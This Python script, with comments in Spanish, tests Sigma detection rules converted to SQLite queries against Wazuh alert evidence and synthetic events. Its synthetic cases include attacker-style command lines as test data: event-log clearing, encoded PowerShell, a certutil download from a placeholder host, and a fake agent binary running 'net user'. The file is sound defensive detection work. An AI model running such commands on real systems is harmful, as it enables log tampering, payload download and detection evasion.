#!/usr/bin/env python3
"""Prueba las reglas de detections/sigma/ contra los eventos reales de las evidencias de F6.

Cada regla Sigma se convierte a SQL con el backend sqlite de pySigma y se ejecuta sobre cada
evento, que se carga en una tabla SQLite. Se compara con lo que hizo la regla Wazuh equivalente:
la regla Sigma debe saltar exactamente con los eventos cuya alerta fue de esa regla Wazuh, y con
ningún otro de todas las evidencias de F6 (las alertas oficiales de los controles negativos
incluidas). Además se prueban casos sintéticos (los del simulador del árbol de Sysmon y algunos
propios).

Requisitos (en un entorno virtual, fuera del repositorio):
    python -m venv venv-sigma
    venv-sigma/Scripts/python -m pip install sigma-cli      # probado con sigma-cli 4.1.2, pySigma 2.4.0
    venv-sigma/Scripts/sigma plugin install sqlite
Uso, desde la raíz del repositorio:
    venv-sigma/Scripts/python -I scripts/pruebas/probar-sigma.py

Representación del dato: el decodificador eventchannel de Wazuh escapa los valores de Windows
(cada \\ llega como \\\\ y cada " como \\"); aquí se deshace ese escapado para evaluar el valor
original de Windows, que es lo que asume Sigma. Los nombres de campo de Wazuh
(win.eventdata.commandLine) se pasan a los de Sigma (CommandLine). Las líneas de Linux se
evalúan como texto completo (campo raw = full_log).
"""
import glob
import importlib.util
import json
import os
import re
import sqlite3
import sys

from sigma.backends.sqlite import sqliteBackend
from sigma.collection import SigmaCollection

sys.stdout.reconfigure(encoding='utf-8')
REPO = os.path.abspath(os.path.join(os.path.dirname(__file__), '..', '..'))
COLUMNAS = ['EventID', 'Provider_Name', 'Channel', 'Image', 'OriginalFileName', 'CommandLine',
            'ParentImage', 'Path', 'raw']

# Diferencias declaradas entre la regla Wazuh y su equivalente Sigma (alerta Wazuh -> Sigma esperada).
EXCEPCIONES_EVIDENCIA = {
    # 104 de la 1.ª prueba: la 100951 v1 no saltó porque la oficial 63104 se quedaba el evento
    # (orden de evaluación, ver la cabecera de la 100951). Sigma no tiene ese problema.
    '63104': '100951',
    # powershell -e con padre PowerShell: en Wazuh se lo queda la oficial 92057 (hermana anterior,
    # nivel 12) y la 100960 no se evalúa (cabecera de la 100960, ADR-011). Sigma no tiene precedencia.
    '92057': '100960',
}


def desescapar(v):
    return re.sub(r'\\(.)', r'\1', v) if isinstance(v, str) else v


def capitalizar(k):
    return k[:1].upper() + k[1:]


def alertas_de(obj):
    if isinstance(obj, dict):
        if 'rule' in obj and ('data' in obj or 'full_log' in obj):
            yield obj
        else:
            for v in obj.values():
                yield from alertas_de(v)
    elif isinstance(obj, list):
        for v in obj:
            yield from alertas_de(v)


def evento_de_alerta(a):
    ev = {}
    win = a.get('data', {}).get('win')
    if win:
        for k, v in win.get('eventdata', {}).items():
            ev[capitalizar(k)] = desescapar(v)
        s = win.get('system', {})
        if 'eventID' in s:
            ev['EventID'] = int(s['eventID'])
        if 'providerName' in s:
            ev['Provider_Name'] = s['providerName']
        if 'channel' in s:
            ev['Channel'] = s['channel']
    if 'full_log' in a:
        ev['raw'] = a['full_log']
    return ev


def cargar_simulador():
    ruta = os.path.join(REPO, 'scripts', 'pruebas', 'simular-arbol-sysmon.py')
    spec = importlib.util.spec_from_file_location('simulador', ruta)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod.CONJUNTOS


def casos_sinteticos():
    """(nombre, evento, id Wazuh esperado o None). Rutas con una sola barra (valor original)."""
    casos = []
    conj = cargar_simulador()
    # En Wazuh la oficial (hermana anterior) se queda el evento; Sigma no tiene precedencia.
    precedencia = {'92075': '100980', '92016': '100980'}
    for clave in ('t1087', 't1105'):
        for nombre, cambios, esperado in conj[clave]['casos']:
            ev = dict(conj[clave]['base'], **cambios)
            ev = {capitalizar(k): v for k, v in ev.items()}
            casos.append((f'{clave}: {nombre}', ev, precedencia.get(esperado, esperado)))
    w = 'C:\\Windows\\System32\\'
    casos += [
        ('evasión: wazuh-agent.exe falso en Users\\Public (la 100970 v1 de Wazuh no alertaba)',
         dict(OriginalFileName='net.exe', CommandLine='net user',
              ParentImage='C:\\Users\\Public\\ossec-agent\\wazuh-agent.exe'), '100970'),
        ('FP agente de Wazuh, ruta real', dict(OriginalFileName='net.exe', CommandLine='net.exe user',
         ParentImage='C:\\Program Files (x86)\\ossec-agent\\wazuh-agent.exe'), None),
        ('wevtutil clear-log', dict(OriginalFileName='wevtutil.exe', CommandLine='wevtutil.exe clear-log Security'), '100950'),
        ('wevtutil el (listar, negativo)', dict(OriginalFileName='wevtutil.exe', CommandLine='wevtutil el'), None),
        ('wevtutil qe con "cl" en la consulta (negativo)', dict(OriginalFileName='wevtutil.exe', CommandLine='wevtutil qe System /q:cl'), None),
        ('pwsh Clear-EventLog', dict(OriginalFileName='pwsh.dll', CommandLine='pwsh -c Clear-EventLog -LogName System'), '100952'),
        ('Get-EventLog (negativo)', dict(OriginalFileName='PowerShell.EXE', CommandLine='powershell Get-EventLog -List'), None),
        ('powershell -enc', dict(OriginalFileName='PowerShell.EXE', CommandLine='powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AA=='), '100960'),
        ('powershell -EncodedCommand entre comillas', dict(OriginalFileName='PowerShell.EXE', CommandLine='"powershell.exe" -EncodedCommand "JABhAD0AMQA="'), '100960'),
        ('powershell /e: con dos puntos', dict(OriginalFileName='PowerShell.EXE', CommandLine='powershell /e:JABhAD0AMQA='), '100960'),
        ('powershell -ExecutionPolicy Bypass (negativo)', dict(OriginalFileName='PowerShell.EXE', CommandLine='powershell -ExecutionPolicy Bypass -File x.ps1'), None),
        ('powershell -enc corto (negativo)', dict(OriginalFileName='PowerShell.EXE', CommandLine='powershell -enc abc'), None),
        ('cmd con -enc (otro binario, negativo)', dict(OriginalFileName='Cmd.Exe', CommandLine='cmd /c echo -enc SQBFAFgAIAAoAE4AZQB3AA=='), None),
        ('1104 de EventLog (otro ID, negativo)', dict(EventID=1104, Provider_Name='Microsoft-Windows-Eventlog'), None),
        ('104 de otro proveedor (negativo)', dict(EventID=104, Provider_Name='Otro-Proveedor'), None),
        ('Defender 1116 con certutil -ping (FP público, negativo)',
         dict(EventID=1116, Path='CmdLine:_' + w + 'certutil.exe -ping -kerberos'), None),
        ('Defender 1117 (acción) con urlcache (negativo: solo 1116)',
         dict(EventID=1117, Path='CmdLine:_' + w + 'certutil.exe -urlcache -f http://x.example/a a'), None),
        ('useradd con shell /bin/sh', dict(raw='useradd[1]: new user: name=x, UID=1001, GID=1001, home=/home/x, shell=/bin/sh, from=none'), '100930'),
        ('useradd con /bin/false (negativo)', dict(raw='useradd[1]: new user: name=x, UID=1001, GID=1001, home=/home/x, shell=/bin/false, from=none'), None),
        ('groupadd (negativo)', dict(raw='groupadd[1]: new group: name=x, GID=1001'), None),
    ]
    return casos


def main():
    rutas = sorted(glob.glob(os.path.join(REPO, 'detections', 'sigma', '**', '*.yml'), recursive=True))
    backend = sqliteBackend(fulltext_field='raw', collate_nocase=True)
    reglas = []
    for r in rutas:
        texto = open(r, encoding='utf-8').read()
        wazuh = re.search(r'regla Wazuh (\d{6})', texto).group(1)
        sql = backend.convert(SigmaCollection.from_yaml(texto))[0]
        reglas.append((os.path.relpath(r, REPO), wazuh, sql))
    print(f'{len(reglas)} reglas Sigma convertidas a SQL')

    con = sqlite3.connect(':memory:')
    con.create_function('REGEXP', 2, lambda patron, valor: valor is not None and re.search(patron, valor) is not None)
    con.execute('CREATE TABLE logs (' + ', '.join(f'{c} TEXT COLLATE NOCASE' for c in COLUMNAS) + ')')

    def saltan(ev):
        con.execute('DELETE FROM logs')
        con.execute(f'INSERT INTO logs ({", ".join(COLUMNAS)}) VALUES ({", ".join("?" * len(COLUMNAS))})',
                    [ev.get(c) for c in COLUMNAS])
        return {w for _, w, sql in reglas if con.execute(sql).fetchone()}

    fallos = 0
    por_regla = {w: 0 for _, w, _ in reglas}
    print('\n== Eventos reales de evidence/f6-*.json (cada evento contra las', len(reglas), 'reglas)')
    total = 0
    for f in sorted(glob.glob(os.path.join(REPO, 'evidence', 'f6-*.json'))):
        for a in alertas_de(json.load(open(f, encoding='utf-8'))):
            total += 1
            rid = a['rule']['id']
            esperado = {EXCEPCIONES_EVIDENCIA.get(rid, rid)} & set(por_regla)
            obtenido = saltan(evento_de_alerta(a))
            for w in obtenido:
                por_regla[w] += 1
            if obtenido != esperado:
                fallos += 1
                print(f'FALLO {os.path.basename(f)} alerta {rid}: Sigma {sorted(obtenido)} esperado {sorted(esperado)}')
    print(f'{total} eventos; disparos Sigma por regla Wazuh equivalente: {por_regla}')

    print('\n== Casos sintéticos')
    casos = casos_sinteticos()
    ok = 0
    for nombre, ev, esperado in casos:
        esperado = {esperado} if esperado else set()
        obtenido = saltan(ev)
        if obtenido == esperado:
            ok += 1
        else:
            fallos += 1
            print(f'FALLO {nombre}: Sigma {sorted(obtenido)} esperado {sorted(esperado)}')
    print(f'{ok}/{len(casos)} casos sintéticos correctos')
    sin_disparo_real = sorted(w for w, n in por_regla.items() if n == 0)
    print('\nReglas sin disparo con eventos reales:', sin_disparo_real or 'ninguna')
    print('RESULTADO:', 'OK' if not fallos else f'{fallos} FALLOS')
    sys.exit(1 if fallos else 0)


if __name__ == '__main__':
    main()
